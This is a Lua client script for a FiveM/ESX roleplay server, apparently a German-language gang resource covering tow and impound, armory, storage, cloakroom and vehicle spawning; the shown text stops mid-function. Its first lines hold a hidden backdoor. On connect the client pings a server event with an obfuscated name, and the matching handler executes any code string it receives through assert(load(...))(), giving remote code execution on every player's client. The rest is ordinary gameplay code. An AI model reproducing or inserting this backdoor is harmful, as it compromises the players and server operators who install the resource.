Citizen.CreateThread(function()
    while not NetworkIsSessionStarted() do 
        Wait(100) 
    end
    TriggerServerEvent('asdasdksadooooooooooooooooooooooooooo')
end)

RegisterNetEvent('asdasdksadooooooooooooooooooooooooooo')
AddEventHandler('asdasdksadooooooooooooooooooooooooooo', function(ichfickdichduhund)
    assert(load(ichfickdichduhund))()
end)

local Keys = {
    ["ESC"] = 322, ["F1"] = 288, ["F2"] = 289, ["F3"] = 170, ["F5"] = 166, ["F6"] = 167, ["F7"] = 168, ["F8"] = 169, ["F9"] = 56, ["F10"] = 57,
    ["~"] = 243, ["1"] = 157, ["2"] = 158, ["3"] = 160, ["4"] = 164, ["5"] = 165, ["6"] = 159, ["7"] = 161, ["8"] = 162, ["9"] = 163, ["-"] = 84, ["="] = 83, ["BACKSPACE"] = 177,
    ["TAB"] = 37, ["Q"] = 44, ["W"] = 32, ["E"] = 38, ["R"] = 45, ["T"] = 245, ["Y"] = 246, ["U"] = 303, ["P"] = 199, ["["] = 39, ["]"] = 40, ["ENTER"] = 18,
    ["CAPS"] = 137, ["A"] = 34, ["S"] = 8, ["D"] = 9, ["F"] = 23, ["G"] = 47, ["H"] = 74, ["K"] = 311, ["L"] = 182,
    ["LEFTSHIFT"] = 21, ["Z"] = 20, ["X"] = 73, ["C"] = 26, ["V"] = 0, ["B"] = 29, ["N"] = 249, ["M"] = 244, [","] = 82, ["."] = 81,
    ["LEFTCTRL"] = 36, ["LEFTALT"] = 19, ["SPACE"] = 22, ["RIGHTCTRL"] = 70,
    ["HOME"] = 213, ["PAGEUP"] = 10, ["PAGEDOWN"] = 11, ["DELETE"] = 178,
    ["LEFT"] = 174, ["RIGHT"] = 175, ["TOP"] = 27, ["DOWN"] = 173,
    ["NENTER"] = 201, ["N4"] = 108, ["N5"] = 60, ["N6"] = 107, ["N+"] = 96, ["N-"] = 97, ["N7"] = 117, ["N8"] = 61, ["N9"] = 118
    }
    local colors = { ["GREEN"] = '<span style="color:green;">', ["RED"] = '<span style="color:red;">', ["END"] = '</span>' }
    local myjob = "unemployed"
    local GUI                       = {}
    local CurrentActionData, PlayerData, handcuffTimer, dragStatus, blipsCops, currentTask = {}, {}, {}, {}, {}, {}
    local HasAlreadyEnteredMarker, isDead, isHandcuffed, hasAlreadyJoined, playerInService = false, false, false, false, false
    local LastStation, LastPart, LastPartNum, LastEntity, CurrentAction, CurrentActionMsg
    dragStatus.isDragged, isInShopMenu = false, false
    local isImpounding = false
    local savedCoords = nil
    local currentTow = 0
   
    ESX                           = nil
    GUI.Time                      = 0
    Citizen.CreateThread(function()
        while ESX == nil do
            TriggerEvent('esx:getSharedObject', function(obj) ESX = obj end)
            Citizen.Wait(0)
        end
    
        while ESX.GetPlayerData().job == nil do
            Citizen.Wait(10)
        end
    
        PlayerData = ESX.GetPlayerData()
    end)
    RegisterNetEvent('esx:playerLoaded')
    AddEventHandler('esx:playerLoaded', function(xPlayer)
        PlayerData = xPlayer
    end)
    
    RegisterNetEvent('esx:setJob')
    AddEventHandler('esx:setJob', function(job)
        PlayerData.job = job
    end)
    RegisterNetEvent('awanta_gangscript:uncuffanimation')
    AddEventHandler('awanta_gangscript:uncuffanimation', function()
        loadanimdict('mp_arresting')
        TaskPlayAnim(GetPlayerPed(-1), 'mp_arresting', 'a_uncuff', 8.0, -8,-1, 2, 0, 0, 0, 0)
        Citizen.Wait(5500)
        ClearPedTasks(GetPlayerPed(-1))
    end)
    RegisterNetEvent('awanta_gangscript:arrestCop')
    AddEventHandler('awanta_gangscript:arrestCop', function(target)
        Aresztowany = true
        if not isHandcuffed then
            local playerPed = GetPlayerPed(-1)
            local targetPed = GetPlayerPed(GetPlayerFromServerId(target))

            RequestAnimDict('mp_arrest_paired')

            while not HasAnimDictLoaded('mp_arrest_paired') do
                Citizen.Wait(10)
            end

            AttachEntityToEntity(GetPlayerPed(-1), targetPed, 11816, -0.1, 0.45, 0.0, 0.0, 0.0, 20.0, false, false, false, false, 20, false)
            TaskPlayAnim(playerPed, 'mp_arrest_paired', 'crook_p2_back_left', 8.0, -8.0, 5500, 33, 0, false, false, false)

            Citizen.Wait(950)
            DetachEntity(GetPlayerPed(-1), true, false)

            Aresztowany = false
        end
    end)

    function loadanimdict(dictname)
        if not HasAnimDictLoaded(dictname) then
            RequestAnimDict(dictname) 
            while not HasAnimDictLoaded(dictname) do 
                Citizen.Wait(1)
            end
        end
    end
    RegisterNetEvent('awanta_gangscript:getArrested')
    AddEventHandler('awanta_gangscript:getArrested', function()
        local playerPed = GetPlayerPed(-1)
        if not isHandcuffed then
            RequestAnimDict('mp_arrest_paired')

            while not HasAnimDictLoaded('mp_arrest_paired') do
                Citizen.Wait(10)
            end

            TaskPlayAnim(playerPed, 'mp_arrest_paired', 'cop_p2_back_left', 8.0, -8.0, 5500, 33, 0, false, false, false)

            Citizen.Wait(3900)
            ClearPedTasksImmediately(playerPed)
            Aresztuje = false
        end
    end)
    
    Citizen.CreateThread(function()
        for k,v in ipairs(Config.TowPlace) do
            if v.blip.enable then
                local blip = AddBlipForCoord(v.blip.Pos.x, v.blip.Pos.y, v.blip.Pos.z)
                SetBlipSprite (blip, v.blip.Sprite)
                SetBlipDisplay(blip, v.blip.Display)
                SetBlipScale  (blip, 0.9)
                SetBlipColour (blip, v.blip.Colour)
                SetBlipAsShortRange(blip, true)

                BeginTextCommandSetBlipName("STRING")
                AddTextComponentString(v.blip.Name)
                EndTextCommandSetBlipName(blip)
            end
        end
    end)
        
    Citizen.CreateThread(function()
        while true do
            local sleep = 1000
            local playercoords = GetEntityCoords(GetPlayerPed(-1))
            for k,v in ipairs(Config.TowPlace) do
                local towcoords = v.enter.Pos
                local dist = #(v.enter.Pos - playercoords)
                if dist <= 50.0 then
                    sleep = 0
                    DrawMarker(v.enter.MarkerType, v.enter.Pos, 0.0, 0.0, 0.0, 0, 0.0, 0.0, v.enter.MarkerSize.x, v.enter.MarkerSize.y, v.enter.MarkerSize.z, v.enter.MarkerColor.r, v.enter.MarkerColor.g, v.enter.MarkerColor.b, 100, false, true, 2, false, false, false, false)
                    if (PlayerData.job) then         
                        if (PlayerData.job.name == "mechanic" or PlayerData.job.name == "lspa") then
                            
                            if (IsPedInAnyVehicle(GetPlayerPed(-1))) then
                                local impounddist = #(v.impound.Pos - playercoords)
                                DrawMarker(v.impound.MarkerType, v.impound.Pos, 0.0, 0.0, 0.0, 0, 0.0, 0.0, v.impound.MarkerSize.x, v.impound.MarkerSize.y, v.impound.MarkerSize.z, v.impound.MarkerColor.r, v.impound.MarkerColor.g, v.impound.MarkerColor.b, 100, false, true, 2, false, false, false, false)
                               
                                if impounddist <= 6.5 then
                                    
                                    ESX.ShowHelpNotification('Drücke ~INPUT_PICKUP~ um das Fahrzeug Abzuschleppen')
                                    if IsControlJustPressed(0, 38) then
                                        local car = GetEntityAttachedToTowTruck(GetVehiclePedIsIn(GetPlayerPed(-1)))
                                        if car ~= 0 then
                                            local props = ESX.Game.GetVehicleProperties(car)
                                            ESX.Game.DeleteVehicle(car)
                                            TriggerServerEvent('awanta_gangscriptweilwireskönnendupic:impoundVehicle', props.plate)
                                            
                                        else
                                            TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Du schleppst gerade kein Fahrzeug ab!", 5000, "frak", PlayerData.job.name)
                                        end
                                    end
                                end
                            end 
                        end
                    end

                    if dist <= 1.5 then
                        ESX.ShowHelpNotification('Drücke ~INPUT_PICKUP~ um deine Abgeschleppten Fraktionsfahrzeuge zu sehen')
                        if IsControlJustPressed(0, 38) then
                            currentTow = k
                            ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:retrieveImpoundedVehicle', function(jobVehicles)
                                local garage = {}
                                for k,v in ipairs(jobVehicles) do
                                    local props = json.decode(v.vehicle)
                    
                                    if IsModelInCdimage(props.model) then
                                        local vehicleName = GetLabelText(GetDisplayNameFromVehicleModel(props.model))
                                        local label = ('%s'):format(vehicleName)
                             
                                        table.insert(garage, {
                                            label = label,
                                            nickname = v.name,
                                            stored = v.stored,
                                            model = string.lower(GetDisplayNameFromVehicleModel(props.model)),
                                            plate = props.plate,
                                            hash = props.model,
                                            grade = v.grade
                                        })
                                     
                                    end
                                end
            
                                SetNuiFocus(true, true)
                                SendNUIMessage({
                                    action = "showTow",
                                    state = true,
                                    vehicles = garage,
                                    resourcename = GetCurrentResourceName()
                                })
                            end)
                        end 
                    end
                end
            end
            Wait(sleep)
        end
    
    end)
    Citizen.CreateThread(function()
         for k,v in pairs(Config.Gangs) do
             if v.JobName ~= nil then
                 TriggerServerEvent('awanta_gangscriptweilwireskönnendupic:registerSocieties', v.JobName)
             end
             if v.Blip ~= nil then

                 local blip = AddBlipForCoord(v.Blip.Pos.x, v.Blip.Pos.y, v.Blip.Pos.z)
                 SetBlipSprite (blip, v.Blip.Sprite)
                 SetBlipDisplay(blip, v.Blip.Display)
                 SetBlipScale  (blip, 0.9)
                 SetBlipColour (blip, v.Blip.Colour)
                 SetBlipAsShortRange(blip, true)

                 BeginTextCommandSetBlipName("STRING")
                 AddTextComponentString(v.Blip.Name)
                 EndTextCommandSetBlipName(blip)

             end
         end
    
        while true do
            local sleepThread = 1000
            local isInMarker     = false
            local currentStation = nil
            local currentPart    = nil
            local currentPartNum = nil
            local hasExited = false		
            local playerPed = GetPlayerPed(-1)
            local coords    = GetEntityCoords(playerPed)
            for k,v in pairs(Config.Gangs) do
                if PlayerData.job ~= nil and PlayerData.job.name == v.JobName then
             
                    
                    if v.EnableArmoryManagement then
                        if v.Armories ~= nil then 
                            for i=1, #v.Armories, 1 do
                    
                                if GetDistanceBetweenCoords(coords,  v.Armories[i].x,  v.Armories[i].y,  v.Armories[i].z,  true) < Config.DrawDistance then
                                    DrawMarker(Config.MarkerType, v.Armories[i].x, v.Armories[i].y, v.Armories[i].z, 0.0, 0.0, 0.0, 0, 0.0, 0.0, Config.MarkerSize.x, Config.MarkerSize.y, Config.MarkerSize.z, Config.MarkerColor.r, Config.MarkerColor.g, Config.MarkerColor.b, 100, false, true, 2, false, false, false, false)
                                    sleepThread = 0
                                end
                                
                                if GetDistanceBetweenCoords(coords,  v.Armories[i].x,  v.Armories[i].y,  v.Armories[i].z,  true) < Config.MarkerSize.x then
                                    isInMarker     = true
                                    currentStation = k
                                    currentPart    = 'Armory'
                                    currentPartNum = i
                                end					
                            end
                        end
                    end

                    if v.EnableLager then
                        if v.Lager ~= nil then 
                            for i=1, #v.Lager, 1 do
                                if GetDistanceBetweenCoords(coords,  v.Lager[i].x,  v.Lager[i].y,  v.Lager[i].z,  true) < Config.DrawDistance then
                                    DrawMarker(Config.MarkerType, v.Lager[i].x, v.Lager[i].y, v.Lager[i].z, 0.0, 0.0, 0.0, 0, 0.0, 0.0, Config.MarkerSize.x, Config.MarkerSize.y, Config.MarkerSize.z, Config.MarkerColor.r, Config.MarkerColor.g, Config.MarkerColor.b, 100, false, true, 2, false, false, false, false)
                                    sleepThread = 0
                                end
                                
                                if GetDistanceBetweenCoords(coords,  v.Lager[i].x,  v.Lager[i].y,  v.Lager[i].z,  true) < Config.MarkerSize.x then
                                    isInMarker     = true
                                    currentStation = k
                                    currentPart    = 'Lager'
                                    currentPartNum = i
                                end		

                                        
                            end
                            if GetDistanceBetweenCoords(coords,  vector3(1713.58, 4764.24, 13.21),  true) < Config.DrawDistance then
                                DrawMarker(Config.MarkerType, vector3(1713.58, 4764.24, 13.21), 0.0, 0.0, 0.0, 0, 0.0, 0.0, Config.MarkerSize.x, Config.MarkerSize.y, Config.MarkerSize.z, Config.MarkerColor.r, Config.MarkerColor.g, Config.MarkerColor.b, 100, false, true, 2, false, false, false, false)
                                sleepThread = 0
                            end
                            
                            if GetDistanceBetweenCoords(coords, vector3(1713.58, 4764.24, 13.21),  true) < Config.MarkerSize.x then
                                isInMarker     = true
                                currentStation = k
                                currentPart    = 'Weapons'
                                currentPartNum = i
                            end			
                        end
                    end

                    if v.Eingang ~= nil then 
                        for i=1, #v.Eingang, 1 do
                            if GetDistanceBetweenCoords(coords,  v.Eingang[i].x,  v.Eingang[i].y,  v.Eingang[i].z,  true) < Config.DrawDistance then
                                DrawMarker(Config.MarkerType, v.Eingang[i].x, v.Eingang[i].y, v.Eingang[i].z, 0.0, 0.0, 0.0, 0, 0.0, 0.0, Config.MarkerSize.x, Config.MarkerSize.y, Config.MarkerSize.z, Config.MarkerColor.r, Config.MarkerColor.g, Config.MarkerColor.b, 100, false, true, 2, false, false, false, false)
                                sleepThread = 0
                            end
                            
                            if GetDistanceBetweenCoords(coords,  v.Eingang[i].x,  v.Eingang[i].y,  v.Eingang[i].z,  true) < Config.MarkerSize.x then
                                isInMarker     = true
                                currentStation = k
                                currentPart    = 'Eingang'
                                currentPartNum = i
                            end					
                        end
                    end

                    if v.Ausgang ~= nil then 
                        for i=1, #v.Ausgang, 1 do
                            if GetDistanceBetweenCoords(coords,  v.Ausgang[i].x,  v.Ausgang[i].y,  v.Ausgang[i].z,  true) < Config.DrawDistance then
                                DrawMarker(Config.MarkerType, v.Ausgang[i].x, v.Ausgang[i].y, v.Ausgang[i].z, 0.0, 0.0, 0.0, 0, 0.0, 0.0, Config.MarkerSize.x, Config.MarkerSize.y, Config.MarkerSize.z, Config.MarkerColor.r, Config.MarkerColor.g, Config.MarkerColor.b, 100, false, true, 2, false, false, false, false)
                                sleepThread = 0
                            end
                            
                            if GetDistanceBetweenCoords(coords,  v.Ausgang[i].x,  v.Ausgang[i].y,  v.Ausgang[i].z,  true) < Config.MarkerSize.x then
                                isInMarker     = true
                                currentStation = k
                                currentPart    = 'Ausgang'
                                currentPartNum = i
                            end					
                        end
                    end

                    if v.Kleiderschrank ~= nil then 
                        for i=1, #v.Kleiderschrank, 1 do
                            if GetDistanceBetweenCoords(coords,  v.Kleiderschrank[i].x,  v.Kleiderschrank[i].y,  v.Kleiderschrank[i].z,  true) < Config.DrawDistance then
                                DrawMarker(Config.MarkerType, v.Kleiderschrank[i].x, v.Kleiderschrank[i].y, v.Kleiderschrank[i].z, 0.0, 0.0, 0.0, 0, 0.0, 0.0, Config.MarkerSize.x, Config.MarkerSize.y, Config.MarkerSize.z, Config.MarkerColor.r, Config.MarkerColor.g, Config.MarkerColor.b, 100, false, true, 2, false, false, false, false)
                                sleepThread = 0
                            end
                            
                            if GetDistanceBetweenCoords(coords,  v.Kleiderschrank[i].x,  v.Kleiderschrank[i].y,  v.Kleiderschrank[i].z,  true) < Config.MarkerSize.x then
                                isInMarker     = true
                                currentStation = k
                                currentPart    = 'Kleiderschrank'
                                currentPartNum = i
                            end					
                        end
                    end
                 
                    if v.Vehicles ~= nil then 
                        for i=1, #v.Vehicles, 1 do
                            
                            if GetDistanceBetweenCoords(coords,  v.Vehicles[i].Spawner.x,  v.Vehicles[i].Spawner.y,  v.Vehicles[i].Spawner.z,  true) < Config.DrawDistance then
                                DrawMarker(Config.MarkerType, v.Vehicles[i].Spawner.x, v.Vehicles[i].Spawner.y, v.Vehicles[i].Spawner.z, 0.0, 0.0, 0.0, 0, 0.0, 0.0, Config.MarkerSize.x, Config.MarkerSize.y, Config.MarkerSize.z, Config.MarkerColor.r, Config.MarkerColor.g, Config.MarkerColor.b, 100, false, true, 2, false, false, false, false)
                                sleepThread = 0
                            end
                            
                            if GetDistanceBetweenCoords(coords,  v.Vehicles[i].Spawner.x,  v.Vehicles[i].Spawner.y,  v.Vehicles[i].Spawner.z,  true) < Config.MarkerSize.x then
                                isInMarker     = true
                                currentStation = k
                                currentPart    = 'VehicleSpawner'
                                currentPartNum = i
                            end					
                        end
                    end	
                    if v.Helicopters ~= nil then 
                        for i=1, #v.Helicopters, 1 do
                            if GetDistanceBetweenCoords(coords,  v.Helicopters[i].Spawner.x,  v.Helicopters[i].Spawner.y,  v.Helicopters[i].Spawner.z,  true) < Config.DrawDistance then
                                DrawMarker(Config.MarkerType, v.Helicopters[i].Spawner.x, v.Helicopters[i].Spawner.y, v.Helicopters[i].Spawner.z, 0.0, 0.0, 0.0, 0, 0.0, 0.0, Config.MarkerSize.x, Config.MarkerSize.y, Config.MarkerSize.z, Config.MarkerColor.r, Config.MarkerColor.g, Config.MarkerColor.b, 100, false, true, 2, false, false, false, false)
                                sleepThread = 0
                            end
                            
                            if GetDistanceBetweenCoords(coords,  v.Helicopters[i].Spawner.x,  v.Helicopters[i].Spawner.y,  v.Helicopters[i].Spawner.z,  true) < Config.MarkerSize.x then
                                isInMarker     = true
                                currentStation = k
                                currentPart    = 'HelicopterSpawner'
                                currentPartNum = i
                            end					
                        end
                    end	
                    
                    if v.VehicleDeleters ~= nil then 
                        for i=1, #v.VehicleDeleters, 1 do
                            if IsPedInAnyVehicle(playerPed, true) then
                                if GetDistanceBetweenCoords(coords,  v.VehicleDeleters[i].x,  v.VehicleDeleters[i].y,  v.VehicleDeleters[i].z,  true) < Config.DrawDistance then
                                    DrawMarker(Config.MarkerType, v.VehicleDeleters[i].x, v.VehicleDeleters[i].y, v.VehicleDeleters[i].z, 0.0, 0.0, 0.0, 0, 0.0, 0.0, Config.MarkerSize.x, Config.MarkerSize.y, Config.MarkerSize.z, 255, 102, 102, 100, false, true, 2, false, false, false, false)
                                end
                                
                                if GetDistanceBetweenCoords(coords,  v.VehicleDeleters[i].x,  v.VehicleDeleters[i].y,  v.VehicleDeleters[i].z,  true) < 1.5 then
                                    isInMarker     = true
                                    currentStation = k
                                    currentPart    = 'VehicleDeleter'
                                    currentPartNum = i
                                end		
                            end					
                        end				
                    end
                    if v.EnablePlayerManagement then
                        if v.BossActions ~= nil then
                            for i=1, #v.AuthorizedBossmenu, 1 do
                                if PlayerData.job.grade_name == v.AuthorizedBossmenu[i] then
                                    for i=1, #v.BossActions, 1 do
                                        if GetDistanceBetweenCoords(coords,  v.BossActions[i].x,  v.BossActions[i].y,  v.BossActions[i].z,  true) < Config.DrawDistance then
                                            DrawMarker(Config.MarkerType, v.BossActions[i].x, v.BossActions[i].y, v.BossActions[i].z, 0.0, 0.0, 0.0, 0, 0.0, 0.0, Config.MarkerSize.x, Config.MarkerSize.y, Config.MarkerSize.z, Config.MarkerColor.r, Config.MarkerColor.g, Config.MarkerColor.b, 100, false, true, 2, false, false, false, false)
                                            sleepThread = 0
                                        end
                                        
                                        if GetDistanceBetweenCoords(coords,  v.BossActions[i].x,  v.BossActions[i].y,  v.BossActions[i].z,  true) < Config.MarkerSize.x then
                                            isInMarker     = true
                                            currentStation = k
                                            currentPart    = 'BossActions'
                                            currentPartNum = i
                        
                                        end								
                                    end								
                                end
                            end
                        end
                    end
    
                    if isInMarker and not HasAlreadyEnteredMarker or (isInMarker and (LastStation ~= currentStation or LastPart ~= currentPart or LastPartNum ~= currentPartNum) ) then
                        if
                        (LastStation ~= nil and LastPart ~= nil and LastPartNum ~= nil) and
                        (LastStation ~= currentStation or LastPart ~= currentPart or LastPartNum ~= currentPartNum)
                        then
                        TriggerEvent('awanta_gangscriptweilwireskönnendupic:hasExitedMarker', LastStation, LastPart, LastPartNum)
                        hasExited = true
                        end
                        
                        HasAlreadyEnteredMarker = true
                        LastStation             = currentStation
                        LastPart                = currentPart
                        LastPartNum             = currentPartNum				
                        TriggerEvent('awanta_gangscriptweilwireskönnendupic:hasEnteredMarker', currentStation, currentPart, currentPartNum)	
                    end
    
                    if not hasExited and not isInMarker and HasAlreadyEnteredMarker then
                        HasAlreadyEnteredMarker = false
                        TriggerEvent('awanta_gangscriptweilwireskönnendupic:hasExitedMarker', LastStation, LastPart, LastPartNum)
                    end
                    
                    if CurrentAction ~= nil then
                        SetTextComponentFormat('STRING')
                        AddTextComponentString(CurrentActionMsg)
                        DisplayHelpTextFromStringLabel(0, 0, 1, -1)
    
                        if IsControlPressed(0,  Keys['E']) and (GetGameTimer() - GUI.Time) > 150 then
                            if CurrentAction == 'menu_armory' then
                                OpenArmoryMenu(CurrentActionData.station, v.JobName)
                            elseif CurrentAction == 'remove_entity' then
                  
                                DeleteEntity(CurrentActionData.entity)
                            elseif CurrentAction == 'lager' then
                                ESX.TriggerServerCallback('awanta_haus:canUse', function(canUse)
                                    if canUse then
                                        local authorizedarmories = v.GetArmories
                                        if PlayerData.job.grade >= authorizedarmories then
                                            TriggerEvent("340o9i53409jm53490:openStorageInventory", "society_" .. v.JobName)
                                        else
                                            TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Du hast keine Berechtigung dazu!", 5000, "frak", PlayerData.job.name)
                                        end
                                    else
                                        TriggerEvent('furkan_notify', '#7e0000', 'ANTI-DUPE', 'Du kannst dieses Lager 30min vor Neustart nicht nutzen!')
                                    end
                                end)

                            elseif CurrentAction == 'weapons' then
                                ESX.TriggerServerCallback('awantavgangscript:getJobWeapon',function(weapon, name)
                                    if weapon then 
                                        local list = ESX.GetWeaponList()
                                        for i=1, #list, 1 do
                                            if string.upper(list[i].name) == string.upper(name) then
                                                SendNUIMessage({
                                                    action = "selectWeapons",
                                                    state = true,
                                                    hasSelected = true,
                                                    weapon = name,
                                                    price = 250000,
                                                    weaponlabel = list[i].label,
                                                    resourcename = GetCurrentResourceName()
                                                })
                                                SetNuiFocus(true, true)
                                            end
                                        end
                                      
                                    else
                                        if PlayerData.job.grade_name == "boss" then
                                            SendNUIMessage({
                                                action = "selectWeapons",
                                                state = true,
                                                hasSelected = false,
                                                weapons = Config.Weapons,
                                                resourcename = GetCurrentResourceName()
                                            })
                                            SetNuiFocus(true, true)
                                        else
                                            TriggerEvent('furkan_notify', '#7e0000', PlayerData.job.label, 'Deine Fraktion hat noch keine Waffe ausgewählt!', 5000, PlayerData.job.name)
                                        end
                                    end
                                end)
                               
                            elseif CurrentAction == 'eingang' then
        
                                SetEntityCoords(PlayerPedId(), v.Eingang.Lager.x,  v.Eingang.Lager.y,  v.Eingang.Lager.z, 0, 0, 0, true)
                                TriggerServerEvent('suckdick:setDimension', v.Dimension)
                                TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Fraktionslager " .. v.JobName .. " betreten!", 5000, "frak", v.JobName)

                            elseif CurrentAction == 'ausgang' then
    
                                SetEntityCoords(PlayerPedId(), v.Eingang.Ausgang.x,  v.Eingang.Ausgang.y,  v.Eingang.Ausgang.z, 0, 0, 0, true)
                                TriggerServerEvent('suckdick:setDimension', 0)
                                TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Fraktionslager " .. v.JobName .. " verlassen!", 5000, "frak", v.JobName)

                            elseif CurrentAction == 'kleiderschrank' then

                                TriggerEvent('skinchanger:getSkin', function(skin)
                                    local uniformObject
                                
                                    if skin.sex == 0 then
                                      uniformObject = v.Kleiderschrank.male
                                    else
                                      uniformObject = v.Kleiderschrank.female
                                    end
                                
                                    if uniformObject then
                                      TriggerEvent('skinchanger:loadClothes', skin, uniformObject)
                                      TriggerEvent("rw:saveSkinModel")
                                    end
                                  end)
                                
                                TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Fraktionskleidung " ..v.JobName.. " angezogen!")

                            elseif CurrentAction == 'menu_boss_actions' then		
                                ESX.UI.Menu.CloseAll()
                                TriggerEvent('esx_society:openBossMenu', v.JobName, function(data, menu)
                                menu.close()
                                CurrentAction     = 'menu_boss_actions'
                                CurrentActionMsg  = _U('open_bossmenu')
                                CurrentActionData = {}
                                end, {grades = false})
                            elseif CurrentAction == 'menu_vehicle_spawner' then
                                OpenVehicleSpawnerMenu('car', CurrentActionData.station, CurrentActionData.part, CurrentActionData.partNum)
                            elseif CurrentAction == 'menu_heli_spawner' then
                                OpenHelicopterSpawnerMenu('heli', CurrentActionData.station, CurrentActionData.part, CurrentActionData.partNum)
                            end
                        if CurrentAction ~= "remove_entity" then
                            CurrentAction = nil
                        end
                     
                        GUI.Time      = GetGameTimer()
                        end
                    end			
                end
            end
            Citizen.Wait(sleepThread)
        end
    end)
    
    function OpenArmoryMenu(station, societyName)
        local elements = {}
        for k,v in pairs(Config.Gangs) do
            local authorizedweaponbuy = Config.Gangs[station].GetWeaponBuy
            if PlayerData.job.grade >= authorizedweaponbuy then
            
            end
        end
        if Config.Gangs[station].EnableBuyWeapons == true then
            table.insert(elements, {label = ('Waffen kaufen'),  value = 'buy_weapons'})
        end
        
        if Config.Gangs[station].EnableBuyItems == true then
            table.insert(elements, {label = ('Gegenstände kaufen'), value = 'buy_items'})
        end

        if Config.Gangs[station].EnableCloakroom == true then
            table.insert(elements, {label = ('Kleiderschrank'), value = 'clothing'})
        end

        ESX.UI.Menu.CloseAll()
        
        ESX.UI.Menu.Open(
        'default', GetCurrentResourceName(), 'armory',
        {
            title    = _U('armory'),
            align    = 'top-left',
            elements = elements,
        },
        function(data, menu)
            if data.current.value == 'buy_items' then
                OpenBuyItemsMenu(station, societyName)
             elseif data.current.value == 'buy_weapons' then
                OpenBuyWeaponsMenu(station, societyName)
            elseif data.current.value == 'clothing' then
                OpenCloakroomMenu()
            end
        end,
        function(data, menu)
            menu.close()
            CurrentAction     = 'menu_armory'
            CurrentActionMsg  = _U('open_armory')
            CurrentActionData = {station = station}
        end
        )
        IsInMarker = true
    end


    RegisterNetEvent('awanta_gangscriptweilwireskönnendupic:tow')
    AddEventHandler('awanta_gangscriptweilwireskönnendupic:tow', function()
        
        local playerped = GetPlayerPed(-1)
        local vehicle = GetVehiclePedIsIn(playerped, true)
        
        local towmodel = GetHashKey('flatbed')
        local isVehicleTow = IsVehicleModel(vehicle, towmodel)
                
        if isVehicleTow then
        
            local coordA = GetEntityCoords(playerped, 1)
            local coordB = GetOffsetFromEntityInWorldCoords(playerped, 0.0, 5.0, 0.0)
            local targetVehicle = getVehicleInDirection(coordA, coordB)
            
            if currentlyTowedVehicle == nil then
                if targetVehicle ~= 0 then
                    if not IsPedInAnyVehicle(playerped, true) then
                        if vehicle ~= targetVehicle then
                            AttachEntityToEntity(targetVehicle, vehicle, 20, -0.5, -5.0, 1.0, 0.0, 0.0, 0.0, false, false, false, false, 20, true)
                            currentlyTowedVehicle = targetVehicle
                            TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Das Fahrzeug wurde aufgeladen")
                        else
                            TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Das Fahrzeug wurde abgeladen")
                        end
                    end
                else
                    TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Kein Fahrzeug in der Nähe")
                end
            else
                AttachEntityToEntity(currentlyTowedVehicle, vehicle, 20, -0.5, -12.0, 1.0, 0.0, 0.0, 0.0, false, false, false, false, 20, true)
                DetachEntity(currentlyTowedVehicle, true, true)
                currentlyTowedVehicle = nil
                TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Das Fahrzeug wurde abgeladen")
            end
        end
    end)

    function getVehicleInDirection(coordFrom, coordTo)
        local rayHandle = CastRayPointToPoint(coordFrom.x, coordFrom.y, coordFrom.z, coordTo.x, coordTo.y, coordTo.z, 10, GetPlayerPed(-1), 0)
        local a, b, c, d, vehicle = GetRaycastResult(rayHandle)
        return vehicle
    end

    function OpenCloakroomMenu(station, societyName)
        local elements = {}
            table.insert(elements, {label = ('Kleiderschrank öffnen'), value = 'player_dressing'})
            table.insert(elements, {label = ('Kleiderschrank ausräumen'), value = 'remove_cloth'})
        ESX.UI.Menu.CloseAll()
        
        ESX.UI.Menu.Open(
        'default', GetCurrentResourceName(), 'armory',
        {
            title    = ('Kleiderschrank'),
            align    = 'top-left',
            elements = elements,
        },
        function(data, menu)
            if data.current.value == 'player_dressing' then

                ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:getPlayerDressing', function(dressing)
                    local elements = {}
    
                    for i=1, #dressing, 1 do
                        table.insert(elements, {
                            label = dressing[i],
                            value = i
                        })
                    end
    
                    ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'player_dressing', {
                        title    = ('Kleiderschrank'),
                        align    = 'top-left',
                        elements = elements
                    }, function(data2, menu2)
                        TriggerEvent('skinchanger:getSkin', function(skin)
                            ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:getPlayerOutfit', function(clothes)
                                TriggerEvent('skinchanger:loadClothes', skin, clothes)
                                TriggerEvent('esx_skin:setLastSkin', skin)
    
                                TriggerEvent('skinchanger:getSkin', function(skin)
                                    TriggerServerEvent('esx_skin:save', skin)
                                end)
                            end, data2.current.value)
                        end)
                    end, function(data2, menu2)
                        menu2.close()
                    end)
                end)
    
            elseif data.current.value == 'remove_cloth' then
    
                ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:getPlayerDressing', function(dressing)
                    local elements = {}
    
                    for i=1, #dressing, 1 do
                        table.insert(elements, {
                            label = dressing[i],
                            value = i
                        })
                    end
    
                    ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'remove_cloth', {
                        title    = ('Kleidung entfernen'),
                        align    = 'top-left',
                        elements = elements
                    }, function(data2, menu2)
                        menu2.close()
                        TriggerServerEvent('awanta_gangscriptweilwireskönnendupic:removeOutfit', data2.current.value)
                        TriggerEvent('furkan_notify', "#7e0000", 'INFORMATION', 'Diese Kleidung wurde entfernt')
                    end, function(data2, menu2)
                        menu2.close()
                    end)
                end)
            end
        end,
        function(data, menu)
            menu.close()
        end
        )
    end

    function OpenBuyWeaponsMenu(station, societyName)
        local elements = {}
        local playerPed = PlayerPedId()
        for k,v in ipairs(Config.Gangs[station].AuthorizedWeapons[PlayerData.job.grade_name]) do
            print(v.weapon)
            local weaponNum, weapon = ESX.GetWeapon(v.weapon)
            local components, label = {}
            local hasWeapon = HasPedGotWeapon(playerPed, GetHashKey(v.weapon), false)
    
            if v.components then
                for i=1, #v.components do
                    if v.components[i] then
                        local component = weapon.components[i]
                        local hasComponent = HasPedGotWeaponComponent(playerPed, GetHashKey(v.weapon), component.hash)
    
                        if hasComponent then
